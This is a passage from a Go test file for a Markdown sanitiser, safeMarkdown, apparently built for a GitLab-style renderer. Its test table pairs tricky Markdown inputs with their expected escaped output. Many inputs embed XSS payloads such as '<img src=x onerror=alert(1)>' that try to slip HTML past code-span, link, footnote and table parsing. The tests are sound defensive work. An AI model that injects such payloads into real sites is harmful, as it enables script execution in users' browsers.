		{"list fence with a plain language", "- ```go\nif a < b {\n```", "- \\```go\nif a &lt; b {\n```\n```"},
		{"longer run after a list marker", "- ````mermaid\nx", "- \\````mermaid\nx"},
		{"run of backticks inside text", "text ```plantuml", "text \\```plantuml"},
		{"run of tildes inside text", "a ~~~ b", "a \\~~~ b"},

		// Markdown reads these before code spans, so a backtick inside them
		// can't open a span that hides HTML.
		{"link destination with a backtick", "See [a](u`)<img src=x onerror=alert(1)>` here.",
			"See [a](u`)&lt;img src=x onerror=alert(1)&gt;` here."},
		{"reference link with a backtick", "See [a][b`]<img src=x onerror=alert(1)>`.",
			"See [a][b`]&lt;img src=x onerror=alert(1)&gt;`."},
		{"footnote with a backtick", "Note [^a`]<img src=x onerror=alert(1)>` here.\n[^a`]: the note",
			"Note [^a`]&lt;img src=x onerror=alert(1)&gt;` here.\n[^a`]: the note"},
		{"footnote definition with a backtick", "[^a`]: <img src=x onerror=alert(1)> `",
			"[^a`]: &lt;img src=x onerror=alert(1)&gt; `"},
		// GitLab reads {...} after a link as its attributes, quotes and all.
		{"link attributes with a backtick", "[a]{title=\"x`y\"} <img src=x> `z\n\n[a]: /u",
			"[a]{title=\"x`y\"} &lt;img src=x&gt; `z\n\n[a]: /u"},
		{"collapsed reference with attributes", "[a][]{t=\"`\"} <b> `z", "[a][]{t=\"`\"} &lt;b&gt; `z"},
		{"wiki link with a backtick", "See [[a`]]<img src=x onerror=alert(1)>`.",
			"See [[a`]]&lt;img src=x onerror=alert(1)&gt;`."},
		// GitLab reads $`...`$ as maths and renders it itself, so the span isn't kept.
		{"inline maths", "Cost is $`a<b`$ here.", "Cost is $`a&lt;b`$ here."},
		{"dollar on the line before", "Price: $5\n`<b>`", "Price: $5\n`&lt;b&gt;`"},

		// Pipes alone don't make a table: a GFM table needs a delimiter row.
		{"pipes in a code span", "Use `if n < 0 || n > limit {`", "Use `if n < 0 || n > limit {`"},
		{"pipe in a span before a fence", "Replace `a | b` with:\n```go\nif a < b|c {\n```",
			"Replace `a | b` with:\n```go\nif a < b|c {\n```"},
		{"pipes on two lines, no delimiter row", "a | `<b>`\nb | c", "a | `<b>`\nb | c"},
		// On a lazy line after a list item, two hyphens can't underline a heading,
		// so GFM reads them as a delimiter row and splits the span at its pipe.
		{"list item, then two hyphens", "- x\n--\n`<img src=x onerror=alert(1)>|`",
			"- x\n--\n`&lt;img src=x onerror=alert(1)&gt;|`"},
		{"numbered item with a dot, then two hyphens", "1. x\n--\n`<img src=x onerror=alert(1)>|`",
			"1. x\n--\n`&lt;img src=x onerror=alert(1)&gt;|`"},
		{"numbered item with a parenthesis, then spaced hyphens", "1) x\n -- \n`<img src=x onerror=alert(1)>|`",
			"1) x\n -- \n`&lt;img src=x onerror=alert(1)&gt;|`"},
		// Three hyphens after a list item are a rule, which ends the paragraph.
		{"list item, then a rule", "- x\n---\n`<b>|`", "- x\n---\n`<b>|`"},
		// A colon makes a delimiter cell without any pipe.
		{"colon without a pipe", "abc\n:--\n`<img src=x onerror=alert(1)>|`",
			"abc\n:--\n`&lt;img src=x onerror=alert(1)&gt;|`"},
		// Three hyphens alone would be a rule; with a colon they are still a cell.
		{"colon before three hyphens", "abc\n:---\n`<img src=x onerror=alert(1)>|`",
			"abc\n:---\n`&lt;img src=x onerror=alert(1)&gt;|`"},
		{"colon after three hyphens", "abc\n---:\n`<img src=x onerror=alert(1)>|`",
			"abc\n---:\n`&lt;img src=x onerror=alert(1)&gt;|`"},
		// \v and \f become spaces before anything else, as renderers disagree on
		// them: "---\v" would be a delimiter row to cmark-gfm, but "--- " underlines a heading.
		{"vertical tabs around a delimiter cell", "abc\n|\v---\v|\n`<img src=x onerror=alert(1)>|`",
			"abc\n| --- |\n`&lt;img src=x onerror=alert(1)&gt;|`"},
		{"rule ending in a vertical tab", "abc\n---\v\n`<img src=x>|`", "abc\n--- \n`<img src=x>|`"},
		{"rule ending in a form feed", "abc\n---\f\n`<img src=x>|`", "abc\n--- \n`<img src=x>|`"},
		{"control characters", "a\x00<b>\x1b[31m\u009b\u0085c", "a&lt;b&gt;[31mc"},
		// A delimiter cell needs a hyphen, and hyphens alone underline a heading.
		{"row of pipes and colons", "a | `<b>`\n| : |", "a | `<b>`\n| : |"},
		{"heading underline", "a | `<b>`\n---", "a | `<b>`\n---"},

		// Where the extent of code is uncertain, everything is escaped, code too:
		// the text may look odd, but no HTML gets through.
		{"indented fence", "  ```\n<b>\n  ```", "  \\```\n&lt;b&gt;\n  \\```"},
		{"unpaired backtick beside a span", "`<a>` and ` <b>", "`&lt;a&gt;` and ` &lt;b&gt;"},
		{"table", "| a | `<b>` |\n|---|---|", "| a | `&lt;b&gt;` |\n|---|---|"},
		{"table without outer pipes", "a | `<b>`\n--- | :-:", "a | `&lt;b&gt;`\n--- | :-:"},
		{"table before a fence", "| a |\n| - |\n```\n<b>\n```", "| a |\n| - |\n\\```\n&lt;b&gt;\n\\```"},
		{"link before a span", "[x](https://a.example) `<b>`", "[x](https://a.example) `&lt;b&gt;`"},
		{"bare URL before a span", "see https://a.example/x `<b>`", "see https://a.example/x `&lt;b&gt;`"},
		// A bare URL ends with its line, so the next line's spans are kept.
		{"bare URL on the line before", "see https://a.example/x\n`<b>`", "see https://a.example/x\n`<b>`"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			got := safeMarkdown(tt.in)
			if got != tt.want {
				t.Errorf("safeMarkdown(%q) =\n%q\nwant\n%q", tt.in, got, tt.want)
			}
			if text, open := prose(got); open || strings.Contains(text, "<") || strings.Contains(text, "![") {
				t.Errorf("safeMarkdown(%q) = %q leaves a fence open, or HTML or an image outside code", tt.in, got)
			}
			checkFences(t, got)
			checkNoControls(t, got)
		})
	}
}
